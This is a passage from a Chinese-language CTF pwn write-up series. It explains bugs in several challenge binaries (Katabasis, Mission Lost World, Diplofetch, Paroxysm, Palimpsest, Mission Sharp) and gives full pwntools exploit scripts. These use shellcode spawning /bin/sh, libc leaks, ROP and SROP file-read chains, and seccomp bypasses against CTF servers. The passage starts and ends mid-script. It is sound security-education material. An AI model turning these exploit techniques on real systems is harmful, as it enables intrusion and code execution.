elif IOchoice == 2: *# 2 => debug*
    io = gdb.debug(file_name, b_string)
    log.success("Succeed to debug the program!")
    log.info(f"Break_points have been set:\n" + b_string)

elif IOchoice == 3: *# 3 => remote*
    io = remote(target_ip, target_port)
    log.success("Succeed to connect the server!")
    log.info("Good Luck :)")

elif IOchoice == 4: *# 4 => none*
    log.info("No IO!")

else :
    log.error("Invalid choice!")

*#instant debug*
def debug():
    if IOchoice != 0:
        log.error("Invalid IO!")
    else: 
        gdb.attach(io)
        log.success("Succeed to attach debugger to the program!")
        pause()
if file_name != '':
    elf = ELF(file_name)
if libc_name != '':
    libc = ELF(libc_name)
*#-----------------------------------------------------------------------------------------*
*### Part of rename ###*
*#-----------------------------------------------------------------------------------------*
rv = lambda x            : io.recv(x)
rl = lambda a=False      : io.recvline(a)
ru = lambda a,b=True     : io.recvuntil(a,b)
rn = lambda x            : io.recvn(x)
sd = lambda x            : io.send(x)
sl = lambda x            : io.sendline(x)
sa = lambda a,b          : io.sendafter(a,b)
sla = lambda a,b         : io.sendlineafter(a,b)
uu32 = lambda             : u32(io.recv(4).ljust(4,b'\x00'))
uu64 = lambda             : u64(io.recv(6).ljust(8,b'\x00'))
ucny64 = lambda           : u64(io.recv(8).rjust(8,b'\x00'))
inter = lambda           : io.interactive()
lg = lambda s,addr       : log.info('\033[1;31;40m %s --> 0x%x \033[0m' % (s,addr))
pad = lambda a,b           : print("\x1B[1;36m[+]{} =====> 0x%x \x1B[0m".format(a)%b)
cha = lambda x              : str(x).encode()
*#-----------------------------------------------------------------------------------------*
*### Part of exploit ###*
*#-----------------------------------------------------------------------------------------*
shellcode = asm('syscall;mov esi, ecx;mov dl, 0xff;syscall')
sa(b'> ', shellcode)
shellcode = asm('nop') * 8 + asm('mov rsp, 0x400500') + b'jhH\xb8/bin///sPH\x89\xe7hri\x01\x01\x814$\x01\x01\x01\x011\xf6Vj\x08^H\x01\xe6VH\x89\xe61\xd2j;X\x0f\x05'
pause()
sd(shellcode)
inter()
```



<a id="challenge-40"></a>

### Katabasis

检查保护

```YAML
Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```



这个程序本质是一个 vm，解释操作码

菜单有几个功能

```Python
1 load      # 读入 0x180 字节（64 条 × 6 字节）代码
2 run       # 从第 0 条开始执行
3 state     # 打印 tick、r0..r15、非零 qword 内存
4 reset     # vm_reset
0 exit
```

逆向一下可以知道操作码的格式，定长 6 字节指令

|偏移|字段|说明|
|---|---|---|
|\+0|opcode|操作码|
|\+1|rd|寄存器操作数，有符号|
|\+2|rs|寄存器操作数，有符号|
|\+3|imm|16 位小端|

case 2 run之前还有一个 hook

![image\-15\.png](assets/image-15.png)



主要问题在reg\_of\(\)，只检查上界，且是有符号比较

![image\-14\.png](assets/image-14.png)



只要 dil \< 0（0x80–0xff）就完全绕过检查，寄存器指针落到 r0 之前

|虚拟寄存器|实际地址|含义|
|---|---|---|
|`r-1`|`0x4040a0`|`read@libc`|
|`r-2`|`0x404098`|`write@libc`|
|`r-3`|`0x404090`|`strlen@libc`|
|`r-4`|`0x404088`|`setvbuf@libc`|
|`r-5`|`0x404080`|**`hook`**** 函数指针**|

再往前还能摸到 GOT（无 PIE，地址固定，如 \`\-0x14\` 即 \`write@got\`）

g\_arena / mem 在两次 run 之间不会被清空（只有 reset 会），因此可以分阶段

Stage 1泄露 \+ 放置字符串

```Python
r0 = *(r-2)        # write@libc
out r0             # 打印十进制地址
outb newline
r9 = 0
mem[0..7] = "/bin/sh\0"   # 用 stb 逐字节写
halt
```

Stage 2安装 system

```Python
in  r0             # 从 stdin 读 8 字节（离线算好的 system 地址）
*(r-5) = r0        # hook = system
halt
```

这一轮进入 \`run\` 执行完后 hook 被改写



Stage 3触发

再选一次 \`2 run\`：入口直接 \`hook\(mem\)\` → \`system\("/bin/sh"\)\`



#### Exp

```Python
from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
ELF_PATH = './chall'
LIBC_PATH = '/lib/x86_64-linux-gnu/libc.so.6'

io = process(ELF_PATH)
# io = remote('nc1.ctfplus.cn', 34403)
elf = ELF(ELF_PATH)
libc = ELF(LIBC_PATH)

io.recvuntil(b'> ')

def cmd(s):
    io.send(s + b'\x00' * 7)

def load(code):
    cmd(b'1')
    io.send(code)
    io.recvuntil(b'loaded\n')
    io.recvuntil(b'> ')

def ins(op, rd = 0, rs = 0, imm = 0):
    return bytes([op & 0xff, rd & 0xff, rs & 0xff, imm & 0xff, (imm >> 8) & 0xff, 0])

def build(stage):
    return b''.join(stage).ljust(0x180, b'\x00')

stage1 = [
    ins(17, 0, 0xfe),   # r0 = *(r-2) = write@libc
    ins(49, 0, 0),      # out r0
    ins(16, 1, 0, 10),  # r1 = '\n'
    ins(50, 0, 1),      # outb r1
    ins(16, 9, 0, 0),   # r9 = 0
]
for i, ch in enumerate(b'/bin/sh\x00'):
    stage1.append(ins(16, 1, 0, ch))
    stage1.append(ins(35, 9, 1, i))
stage1.append(ins(0))

load(build(stage1))
cmd(b'2')
write_addr = int(io.recvline())
libc.address = write_addr - libc.sym['write']
log.info('libc_base: ' + hex(libc.address))
io.recvuntil(b'> ')

stage2 = [
    ins(48, 0, 0),      # in r0
    ins(17, 0xfb, 0),   # *(r-5) = r0 -> hook = system
    ins(0),
]
load(build(stage2))

cmd(b'2')
io.send(p64(libc.sym['system']))
io.recvuntil(b'> ')

cmd(b'2')
io.sendline(b'cat flag')
io.interactive()
```





<a id="week-3"></a>

## w3

<a id="challenge-75"></a>

### Mission Lost World

全0的ASCII字符shellcode，考查对汇编的熟悉程度，关键思路是通过对目标位置的数据进行运算来拼凑出关键的指令机器码。

```Python
from pwn import *
*#-----------------------------------------------------------------------------------------*
*### Part of Context ###*
*#-----------------------------------------------------------------------------------------*
ifdebug = 0
Arch = 'amd64'
Log = 'debug' if ifdebug else 'info'
context(os='linux', arch=Arch, log_level=Log)
context.terminal = ['tmux', 'sp', '-h']
*#-----------------------------------------------------------------------------------------*
*### Part of IO ###*
*#-----------------------------------------------------------------------------------------*
*# 在 src/ 目录下运行；远程把 IOchoice 改成 3 并填 target_ip / target_port*
file_name = './pwn'
IOchoice = 3  *# 0 => process, 3 => remote*
target_ip = 'nc1.ctfplus.cn'
target_port = 41622

if IOchoice == 0:
    io = process(file_name)
    log.success("Succeed to run the program!")
elif IOchoice == 3:
    io = remote(target_ip, target_port)
    log.success("Succeed to connect the server!")
    log.info("Good Luck :)")
else:
    log.error("Invalid choice!")

rv = lambda x: io.recv(x)
ru = lambda a, b=True: io.recvuntil(a, b)
sd = lambda x: io.send(x)
sl = lambda x: io.sendline(x)
inter = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;31;40m %s --> 0x%x \033[0m' % (s, v))
*#-----------------------------------------------------------------------------------------*
*### Part of exploit ###*
*#-----------------------------------------------------------------------------------------*
*# 入口状态：*
*#   rip = 0x41410000, rbp = 0x41410000, rsp = 0*
*#   rax = rbx = rcx = rdx = rsi = rdi = r8..r15 = 0*
*#   0x41410000 处是一页 RWX，长度 0x1000*
*#*
*# 第一阶段（128 字节，全部可打印）：*
*#   1. xor ax, imm16 造出差值，把 +0x58 的 "@@" 改成 0f 05 (syscall)*
*#   2. imul 造出读缓冲区地址 0x41410081（整页没有全可打印地址）*
*#   3. xor edx, [rbp+0x28] 设置读长度*
*#   4. 跳到 +0x58 执行 read(0, 0x41410081, 0x7e7e7e7e)*
*#   5. syscall 后 sub eax, [rbp+0x28] 置 ZF=0，jnz 到 +0x81*
*#*
*# 第二阶段不再受字符集限制，但要面对 seccomp：*
*#   - 禁止 execve，只能 ORW；*
*#   - 只允许基础 read/write，readv/writev/pread/pwrite/sendfile/splice 等全禁；*
*#   - write 的 fd 必须为 1；*
*#   - loader 在跳入前 close(1)，所以 open("/flag") 会拿到 fd 1；*
*#     读完后 close(1)，再 dup2(2, 1) 把 socket 恢复到 fd 1，才能 write(1)。*
CODE = 0x41410000
BUF  = 0x41410081
FLAG_BUF = 0x41410200

def build_stage1():
    b = bytearray()

    *# 0x00: ax = 0x454f，作为 "@@" -> 0f 05 的异或差*
    b += bytes.fromhex('66 35 4f 45')      *# xor ax, 0x454f*
    *# 0x04: patch word ptr [rbp+0x58]*
    b += bytes.fromhex('66 31 45 58')      *# xor word ptr [rbp+0x58], ax*
    *# 0x08: ax = 0，同时把 rax 清零（syscall 号 read = 0）*
    b += bytes.fromhex('66 35 4f 45')      *# xor ax, 0x454f*
    *# 0x0c: esi = 0x2e316e2f * 0x4f = 0x41410081*
    b += bytes.fromhex('6b 75 24 4f')      *# imul esi, dword ptr [rbp+0x24], 0x4f*
    *# 0x10: edx = 0x7e7e7e7e*
    b += bytes.fromhex('33 55 28')         *# xor edx, dword ptr [rbp+0x28]*
    *# 0x13: 跳到 patch 后的 syscall（next=0x15, +0x43 = 0x58）*
    b += bytes.fromhex('75 43')            *# jnz 0x41410058*
    assert len(b) == 0x15

    b += b'A' * (0x24 - len(b))
    *# 0x24: 0x2e316e2f（字节 "/n1."），乘以 0x4f 得到 0x41410081*
    b += p32(0x2e316e2f)
    *# 0x28: 读长度；syscall 之后也用它来做 sub eax, [rbp+0x28]*
    b += p32(0x7e7e7e7e)
    b += b'A' * (0x58 - len(b))

    *# 0x58: 占位符，patch 后变成 0f 05*
    b += b'@@'
    *# 0x5a: eax = read() 返回值 - 0x7e7e7e7e，结果非 0，ZF=0*
    b += bytes.fromhex('2b 45 28')         *# sub eax, dword ptr [rbp+0x28]*
    *# 0x5d: 跳到第二阶段（next=0x5f, +0x22 = 0x81）*
    b += bytes.fromhex('75 22')            *# jnz 0x41410081*
    b += b'A' * (0x80 - len(b))

    assert len(b) == 0x80
    assert all(0x20 <= x <= 0x7e for x in b), \
        [hex(x) for x in b if not 0x20 <= x <= 0x7e]
    return bytes(b)

stage1 = build_stage1()
lg('stage1_len', len(stage1))
lg('stage1_buf', BUF)
lg('flag_buf', FLAG_BUF)

*# 第二阶段：ORW。execve 被 seccomp 禁止，且 write 只允许 fd 1。*
stage2 = asm(f'''
    mov esp, 0x41410f00

    /* open("/flag", O_RDONLY) -> fd 1, because the loader closed fd 1 */
    mov rdi, 0x67616c662f
    push rdi
    mov rdi, rsp
    xor esi, esi
    xor edx, edx
    mov eax, 2
    syscall

    /* read(flag_fd, 0x41410200, 0x100) */
    mov edi, eax
    mov rsi, {FLAG_BUF:#x}
    mov edx, 0x100
    xor eax, eax
    syscall

    /* close(flag_fd) */
    mov edx, eax
    mov eax, 3
    syscall

    /* dup2(2, 1): restore the socket to fd 1 */
    mov edi, 2
    mov esi, 1
    mov eax, 33
    syscall

    /* write(1, 0x41410200, n) */
    mov edi, 1
    mov rsi, {FLAG_BUF:#x}
    mov eax, 1
    syscall

    /* exit(0) */
    xor edi, edi
    mov eax, 60
    syscall
''')
assert len(stage2) < 0x1000 - 0x81
lg('stage2_len', len(stage2))

ru(b'> ')
sd(stage1)
ru(b'awakens\n')
sd(stage2)

flag = io.recvall(timeout=3)
print(flag)

```

<a id="challenge-78"></a>

### ELF\_mster

自定义计算器把输入编成 ELF，写到 `/tmp/a.out` 再 `execve`。exec 前 seccomp 只放行 `open/read/write/exit/sigreturn`。

生成 ELF 末尾是一条 `syscall`。除法把 `rax` 设成 15，变成 `rt_sigreturn`。`movabs` 能往栈上推 32 个 8 字节，刚好一个 `SigreturnFrame`。

frame 里寄存器当 6 字节 shellcode \+ `jmp rel8`：用 `write` 探测可写地址找回栈，再 ORW `flag.txt`

```Python
#!/usr/bin/env python3
from pwn import *
import sys

context.arch = "amd64"
context.log_level = "info"
pl = []

def chain(code, jmp=3):
    code = asm(code).ljust(6, b"\x90") + b"\xeb" + p8(jmp)
    if len(code) > 8:
        raise SystemExit("code too long")
    pl.append(u64(code))

chain("mov eax, edx; mov edi, edx; syscall")
chain("test rax, rax; jns $+30")
chain("add rsi, r9; jmp $-25")
chain("mov rsp, rsi; push 0")
chain("push r8; push SYS_open; pop rax", jmp=14)
chain("mov rdi, rsp; xor rsi, rsi")
chain("push rsi; pop rdx; push rsp; pop rdi; syscall")
chain("push rax; pop rdi; push r11; pop rdx")
chain("xor eax, eax; push rsp; pop rsi; syscall")
chain("push SYS_write; pop rax; push 1")
chain("pop rdi; syscall")
frame = SigreturnFrame()
frame.rip = 0x313370ED
frame.r8 = u64(b"flag.txt")
frame.r9 = 0x10000
frame.r10 = 0x69420
frame.r11 = pl[10]
frame.r12 = pl[9]
frame.r13 = pl[8]
frame.r14 = pl[7]
frame.r15 = pl[6]
frame.rdi = pl[5]
frame.rsi = 0x7FF000000000
frame.rbp = pl[4]
frame.rbx = pl[3]
frame.rdx = 1
frame.rax = pl[2]
frame.rcx = pl[1]
frame.rsp = pl[0]
inp = b""
for v in reversed(frame.values()):
    inp += b"15/1;" if v == 0x69420 else f"{v};".encode()

def conn():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]), timeout=15)
    return process("./calc")

for i in range(5):
    r = conn()
    r.send(inp)
    out = r.recvrepeat(timeout=25)
    r.close()
    print("try", i, "len", len(out), out[:80])
    if b"SYC{" in out or b"lactf{" in out:
        print(out)
        break
else:
    raise SystemExit("fail")

```

<a id="challenge-58"></a>

### Diplofetch

检查保护

```YAML
Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

其实看看题目名称也能猜到，是个double\-fetch 竞态

validate\_task\(\)第一次检查只要求 declared\_length \<= 0x40正好等于 `dest` 的大小，看起来安全

![image\.png](assets/image%201.png)

睡醒后重新从全局变量读一次长度，只校验 \<= 0x300，在这期间完全可以set\_length\(\)修改一下大小，然后写入完整payload

#### Exp

```Python
from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
ELF_PATH = './chall'

io = process(ELF_PATH)
*# io = remote('nc1.ctfplus.cn', 36752)*
elf = ELF(ELF_PATH)

def cmd(s):
    io.sendlineafter(b'> ', s)

path_str = 0x404010
pop_rdi = 0x4012aa
pop_rsi = 0x4012af
pop_rdx = 0x4012b4
open_addr = 0x401180
read_addr = 0x4010f0
write_addr = 0x401080
exit_addr = 0x4011a0
buf = 0x404500

rop = p64(pop_rdi) + p64(path_str) + p64(pop_rsi) + p64(0) + p64(pop_rdx) + p64(0) + p64(open_addr)
rop += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(buf) + p64(pop_rdx) + p64(0x80) + p64(read_addr)
rop += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(buf) + p64(pop_rdx) + p64(0x80) + p64(write_addr)
rop += p64(pop_rdi) + p64(0) + p64(exit_addr)

payload = (b'A' * 0x48 + rop).ljust(0x300, b'\x00')

cmd(b'1')
io.sendlineafter(b'payload hex: ', payload.hex().encode())

cmd(b'2')
io.sendlineafter(b'copy length: ', b'64')

cmd(b'3')
sleep(0.03)

cmd(b'2')
io.sendlineafter(b'copy length: ', b'768')

sleep(0.5)
io.interactive()
```



<a id="challenge-77"></a>

### Paroxysm

检查保护

```Python
Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
```

main依旧是菜单

选择菜单 1 后，程序用 ucontext 实现协作式 scheduler。每次 create 会 mmap 一块区域当 scene 的栈

makecontext 会在协程栈顶附近保存后继上下文指针，由于这两个区域紧邻，records\[\-1\] 正好对应后继上下文指针槽

![image\.png](assets/image%204.png)



edit中 records\[\-1\] 是刚好可以通过的，可以create后在 records\[0\] 构造 ucontext\_t

- uc\_rsp = rec \+ 0x500

- uc\_rip = libc 里的 mov rax,0xf, syscall

- uc\_fpstate = rec \+ 0x400，mxcsr = 0x1f80

在 rec\+0x500 放 5 个 SigreturnFrame，每帧 rip = syscall; ret，rsp 指向下一个frame，完成SROP链

用 edit 逐 qword 写入 blob。只写非零 qword，但前 0x28 字节强制清零，用来盖掉 scheduler 自己写在记录区开头的种子

edit\(\-1, rec\) 覆盖 uc\_link，再setcontext 触发 SROP



#### Exp

```Python
from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
ELF_PATH = './chall'
LIBC_PATH = './libc.so.6'
FLAG_PATH = b'./flag'

io = process('./chall')
elf = ELF(ELF_PATH)
libc = ELF(LIBC_PATH)

REC_SIZE = 0x1000
SIGRETURN_FRAME_SZ = 248
FRAME_STRIDE = 0x100
NFRAMES = 5

UC_OFF = 0x000
FPSTATE_OFF = 0x400
FRAMES_OFF = 0x500
PATH_OFF = 0xA00
SCRATCH_OFF = 0xB00

UC_FPSTATE_PTR = 0xE0
UC_MXCSR = 0x1C0
UC_RSP = 0xA0
UC_RIP = 0xA8
SF_RSP = 0xA0
TARGET_FD = 3

SIGRETURN_STUB = bytes.fromhex('48c7c00f0000000f05')

def find_sigreturn_stub(libc):
    blob = open(libc.path, 'rb').read()
    for seg in libc.segments:
        if seg.header.p_type != 'PT_LOAD':
            continue
        off, vaddr, filesz = seg.header.p_offset, seg.header.p_vaddr, seg.header.p_filesz
        i = blob.find(SIGRETURN_STUB, off, off + filesz)
        if i != -1:
            return vaddr + (i - off)
    return None

def menu():
    io.recvuntil(b'0) exit\n> ')

def create():
    io.sendline(b'1')
    io.recvuntil(b'scene written.')
    menu()

def inspect(off, length):
    io.send(b'3\n%d\n%d\n' % (off, length))
    raw = io.recvuntil(b'records:')
    while raw.count(b'\n') < (length + 15) // 16:
        raw += io.recvline()
    raw = raw.split(b'records:', 1)[1]
    menu()
    return bytes(int(x, 16) for x in raw.split()[:length])

def qword(off):
    return int.from_bytes(inspect(off, 8), 'little')

def patch(index, value):
    io.send(b'2\n%d\n%d\n' % (index, value))
    io.recvuntil(b'record patched.')
    menu()

def write_block(byte_off, blob, force_zero_prefix = 0):
    assert byte_off % 8 == 0
    blob = blob + b'\x00' * ((-len(blob)) % 8)
    patched = 0
    for i in range(0, len(blob), 8):
        value = int.from_bytes(blob[i:i + 8], 'little')
        if value == 0 and i >= force_zero_prefix:
            continue
        patch((byte_off + i) // 8, value)
        patched += 1
    return patched

def build_blob(stub, syscall_ret, rec, path):
    blob = bytearray(REC_SIZE)

    def put(off, val):
        blob[off:off + 8] = p64(val)

    put(UC_RSP, rec + FRAMES_OFF)
    put(UC_RIP, stub)
    put(UC_FPSTATE_PTR, rec + FPSTATE_OFF)
    blob[UC_MXCSR:UC_MXCSR + 4] = p64(0x1F80)[:4]

    blob[FPSTATE_OFF:FPSTATE_OFF + 2] = p64(0x037F)[:2]
    blob[FPSTATE_OFF + 24:FPSTATE_OFF + 28] = p64(0x1F80)[:4]

    frames = rec + FRAMES_OFF

    def frame(idx, rax, rdi, rsi, rdx):
        f = SigreturnFrame()
        f.rax, f.rdi, f.rsi, f.rdx = rax, rdi, rsi, rdx
        f.rip = syscall_ret
        frame_addr = frames + idx * FRAME_STRIDE
        trigger = frame_addr + SIGRETURN_FRAME_SZ
        f.rsp = trigger
        f.rbx = trigger
        if idx + 1 < NFRAMES:
            blob[FRAMES_OFF + idx * FRAME_STRIDE + SIGRETURN_FRAME_SZ:
                 FRAMES_OFF + idx * FRAME_STRIDE + FRAME_STRIDE] = p64(stub)
        return bytes(f)

    chain = b''
    chain += frame(0, 3, TARGET_FD, 0, 0)
    chain += frame(1, 2, rec + PATH_OFF, 0, 0)
    chain += frame(2, 0, TARGET_FD, rec + SCRATCH_OFF, 0x100)
    chain += frame(3, 1, 1, rec + SCRATCH_OFF, 0x100)
    chain += frame(4, 231, 0, 0, 0)

    for idx in range(NFRAMES):
        start = FRAMES_OFF + idx * FRAME_STRIDE
        blob[start:start + SIGRETURN_FRAME_SZ] = chain[idx * SIGRETURN_FRAME_SZ:(idx + 1) * SIGRETURN_FRAME_SZ]

    last = FRAMES_OFF + (NFRAMES - 1) * FRAME_STRIDE
    blob[last + SF_RSP:last + SF_RSP + 8] = p64(rec + SCRATCH_OFF)

    blob[PATH_OFF:PATH_OFF + len(path) + 1] = path + b'\x00'
    return bytes(blob)

stub_off = find_sigreturn_stub(libc)
log.info('sigreturn_stub_off: ' + hex(stub_off))

menu()
create()

rec = qword(0)
puts_ptr = qword(8)
libc.address = puts_ptr - libc.sym['puts']
log.info('records: ' + hex(rec))
log.info('libc_base: ' + hex(libc.address))

stub = libc.address + stub_off
syscall_ret = next(libc.search(b'\x0f\x05\xc3'))
log.info('sigreturn_stub: ' + hex(stub))
log.info('syscall_ret: ' + hex(syscall_ret))

blob = build_blob(stub, syscall_ret, rec, FLAG_PATH)
end = FRAMES_OFF + NFRAMES * FRAME_STRIDE
n = write_block(0, blob[:end], force_zero_prefix = 0x28)
n += write_block(PATH_OFF, FLAG_PATH + b'\x00')
log.info('patched: ' + str(n))

patch(-1, rec + UC_OFF)
assert qword(-8) == rec + UC_OFF

io.sendline(b'4')
io.interactive()
```



<a id="challenge-59"></a>

### Palimpsest

dump\_record\(\) 用有符号 64 位运算检查 offset \+ length，然后把 offset 加到 g\_view 指针上。取一个很小的负偏移就能让指针落到 g\_view 之前，形成向下的任意读，可以获取g\_key和libc基址

write\_record\(\)里读入0x760能同时覆盖 audit\_record 和返回地址

![image\.png](assets/image%207.png)

审计会用 audit\_mix\(g\_key, 0xA1LL, retaddr\); 重新计算返回值对应的 record，所以只要泄露 key，就能为任意目标返回地址伪造 record



把返回地址改成 resume\_context，它从当前 rsp 读取 0x38 字节，提前准备syscall gadget进行orw



#### Exp

```Python
from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
ELF_PATH = './chall'
LIBC_PATH = './libc.so.6'
FLAG_PATH = b'./flag'

io = process(ELF_PATH)
# io = remote('127.0.0.1', 1337)
elf = ELF(ELF_PATH)
libc = ELF(LIBC_PATH)

READ_LEN = 0x760
VIEW_REACH = 0x8000000

def find_syscall_ret(libc):
    needle = b'\x0f\x05\xc3'
    blob = open(libc.path, 'rb').read()
    for seg in libc.segments:
        if seg.header.p_type != 'PT_LOAD' or not (seg.header.p_flags & 1):
            continue
        start = seg.header.p_offset
        end = start + seg.header.p_filesz
        i = blob.find(needle, start, end)
        if i != -1:
            return libc.address + seg.header.p_vaddr + (i - start)
    return None

def mix(key, tag, ra):
    M = (1 << 64) - 1
    a = key ^ 0xC0FFEE0DD15EA5ED
    b = (tag * 0x100000001B3) & M
    c = (ra * 0x9E3779B97F4A7C15) & M
    for _ in range(6):
        a = ((a << 7) | (a >> 57)) & M
        a ^= (b + 0x165667B19E3779F9) & M
        b = ((b << 11) | (b >> 53)) & M
        b ^= (c + 0x27D4EB2F165667C5) & M
        c = ((c << 17) | (c >> 47)) & M
        c ^= (a + 0x9E3779B97F4A7C15) & M
    return a ^ b ^ c

view = elf.sym['g_view']

def off(addr):
    d = (addr - view) & ((1 << 64) - 1)
    return d if d <= VIEW_REACH else d - (1 << 64)

def dump(addr, length):
    io.sendline(b'1')
    io.recvuntil(b'offset: ')
    io.sendline(str(off(addr)).encode())
    io.recvuntil(b'length: ')
    io.sendline(str(length).encode())
    io.recvuntil(b'record: ')
    raw = b''
    while raw.count(b'\n') < (length + 15) // 16:
        line = io.recvline(timeout = 3)
        if not line:
            break
        raw += line
    return bytes(int(x, 16) for x in raw.split()[:length])

def qword(addr):
    return int.from_bytes(dump(addr, 8), 'little')

def append(payload):
    assert len(payload) == READ_LEN
    io.sendline(b'2')
    io.recvuntil(b'payload: ')
    io.send(payload)

base = elf.sym['g_buf']
g_key = elf.sym['g_key']
resume_ctx = elf.sym['resume_context']
write_record = elf.sym['write_record']
menu = elf.sym['menu']

blob = elf.read(menu, 0x400)
ret_ra = None
for i in range(len(blob) - 5):
    if blob[i] != 0xe8:
        continue
    rel = int.from_bytes(blob[i + 1:i + 5], 'little', signed = True)
    if menu + i + 5 + rel == write_record:
        ret_ra = menu + i + 5
        break
log.info('ret_ra: ' + hex(ret_ra))

io.recvuntil(b'0) quit')

key = qword(g_key)
log.info('audit_key: ' + hex(key))

libc.address = qword(elf.got['read']) - libc.sym['read']
log.info('libc_base: ' + hex(libc.address))

sys_ret = find_syscall_ret(libc)
log.info('syscall_ret: ' + hex(sys_ret))

AUDIT_REC = 0x40
STACK_RET = 0x98
path_off = 0x500
scratch_off = 0x600

payload = bytearray(b'\x00' * READ_LEN)

forged = mix(key, 0xA1, resume_ctx)
payload[AUDIT_REC:AUDIT_REC + 8] = p64(forged)
payload[0x88:0x90] = p64(0)
payload[STACK_RET:STACK_RET + 8] = p64(resume_ctx)

SESS = 0xA0
HOPS = 4

def hop(stage, rax, rdi, rsi, rdx):
    off_ = SESS + stage * 0x38
    payload[off_ + 0x00:off_ + 0x08] = p64(rdi)
    payload[off_ + 0x08:off_ + 0x10] = p64(rsi)
    payload[off_ + 0x10:off_ + 0x18] = p64(rdx)
    payload[off_ + 0x18:off_ + 0x20] = p64(rax)
    payload[off_ + 0x20:off_ + 0x28] = p64(sys_ret)
    if stage + 1 < HOPS:
        payload[off_ + 0x28:off_ + 0x30] = p64(0x30)
        payload[off_ + 0x30:off_ + 0x38] = p64(resume_ctx)
    else:
        payload[off_ + 0x28:off_ + 0x30] = p64(0)

payload[path_off:path_off + len(FLAG_PATH) + 1] = FLAG_PATH + b'\x00'

hop(0, 2, path_off - SESS, 0, 0)
hop(1, 0, 3, scratch_off - (SESS + 0x38), 0x100)
hop(2, 1, 1, scratch_off - (SESS + 2 * 0x38), 0x100)
hop(3, 60, 0, 0, 0)

append(bytes(payload))
io.interactive()
```





<a id="week-4"></a>

## w4

<a id="challenge-100"></a>

### Mission Sharp

栈内存管理器。利用关键是compact函数会构造出越界。

制造空洞

\-\> 第一次整理留下悬空切片

\-\> 精确重叠 view 的 ref 字段

\-\> 构造第二轮搬迁布局

\-\> 检查通过后替换旧 ref

\-\> 错误重定位得到越界窗口

\-\> 泄漏与定向写入

\-\> 控制流劫持

```Python
from pwn import *
import os
import sys

context(os="linux", arch="amd64", log_level="info")

HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.join(HERE, "pwn")
LIBC = os.path.join(HERE, "libc.so.6")
LD = os.path.join(HERE, "ld-linux-x86-64.so.2")

MODE = os.environ.get("MODE", "local")   *# local / remote*
HOST = 'nc1.ctfplus.cn'
PORT = 46407

LIBC_RET = 0x2a1ca      *# return address of main() inside __libc_start_call_main*
SAVED_RIP = 0x1018      *# arena+0x1018 == main's saved RIP*
TARGET_DELTA = 0xF40    *# phase-1 target A moves 0x0 -> 0xf40*

io = None
libc = ELF(LIBC, checksec=False)

def start():
    global io
    io = remote(HOST, PORT)

def menu(choice):
    io.sendlineafter(b"> ", str(choice).encode())

def alloc(size):
    menu(1)
    io.sendlineafter(b"size> ", str(size).encode())
    return int(io.recvline().split()[1], 16)

def free(off):
    menu(2)
    io.sendlineafter(b"id> ", hex(off).encode())
    io.recvline()

def view_new():
    menu(8)
    return int(io.recvline().split()[1], 16)

def slice_new(off, pos, length):
    menu(5)
    io.sendlineafter(b"id> ", hex(off).encode())
    io.sendlineafter(b"off> ", hex(pos).encode())
    io.sendlineafter(b"len> ", hex(length).encode())
    return int(io.recvline().split()[1][1:])

def slice_write(sid, data):
    menu(7)
    io.sendlineafter(b"sid> ", str(sid).encode())
    io.sendlineafter(b"hex> ", data.hex().encode())
    io.recvline()

def obj_write(off, pos, data):
    menu(3)
    io.sendlineafter(b"id> ", hex(off).encode())
    io.sendlineafter(b"off> ", hex(pos).encode())
    io.sendlineafter(b"len> ", hex(len(data)).encode())
    io.sendlineafter(b"hex> ", data.hex().encode())
    io.recvline()

def compact():
    menu(12)
    io.recvline()

def view_read(off):
    menu(9)
    io.sendlineafter(b"id> ", hex(off).encode())
    line = io.recvline()
    return u64(bytes.fromhex(line.split(b"+ ")[1].strip().decode()))

def view_seek(off, delta):
    menu(11)
    io.sendlineafter(b"id> ", hex(off).encode())
    io.sendlineafter(b"delta> ", str(delta).encode())
    io.recvline()

def view_write(off, data):
    menu(10)
    io.sendlineafter(b"id> ", hex(off).encode())
    io.sendlineafter(b"hex> ", data.hex().encode())
    io.recvline()

def build_dangling_slice():
    *# V at 0x0000; pads fill [0x20, 0xf90); D at 0x0f90.*
    *# D's payload offset 4 is at 0x0fa4, which becomes V.ref after compact #1.*
    v = view_new()
    pads = [alloc(0x300) for _ in range(5)] + [alloc(0x10)]
    d = alloc(0x30)
    sid = slice_new(d, 4, 4)

    for p in pads:
        free(p)

    compact()                   *# V -> 0x0fa0, D -> 0x0fc0*
    free(0x0fc0)                *# free D (slice base is stale, so not pinned)*
    return v, sid

def forge_oob_window():
    *# A at 0x0000; pads fill [0x40, 0xf00); O at 0x0f00.*
    *# Live set size = 0x40 + 0x60 + 0x20 = 0xc0, so compact #2 packs to*
    *# 0xf40: A 0xf40, O 0xf80, V 0xfe0.*
    a = alloc(0x30)
    pads = [alloc(0x300) for _ in range(4)] + [alloc(0x270)]
    o = alloc(0x50)

    for p in pads:
        free(p)

    assert a == 0x0000
    assert o == 0x0f00

    *# O's payload offset 0x14 is at 0x0f24.  After O moves to 0x0f80 it*
    *# covers 0x0fa4, the old V.ref slot that phase 3 will re-read.*
    forged = SAVED_RIP - TARGET_DELTA
    obj_write(o, 0x14, p32(forged))

def main():
    start()

    _, sid = build_dangling_slice()

    *# Point the pending reference into A's payload.  A is allocated at 0x0,*
    *# its payload starts at 0x10, so this is a legal reference at check time.*
    forge_oob_window()
    slice_write(sid, p32(0x10))

    compact()                   *# check passes, old slot is overwritten, fix*
    view = 0x0FE0
    leak = view_read(view)
    log.success("saved RIP leak: %#x", leak)

    libc.address = leak - LIBC_RET
    log.success("libc base: %#x", libc.address)

    rop = ROP(libc)
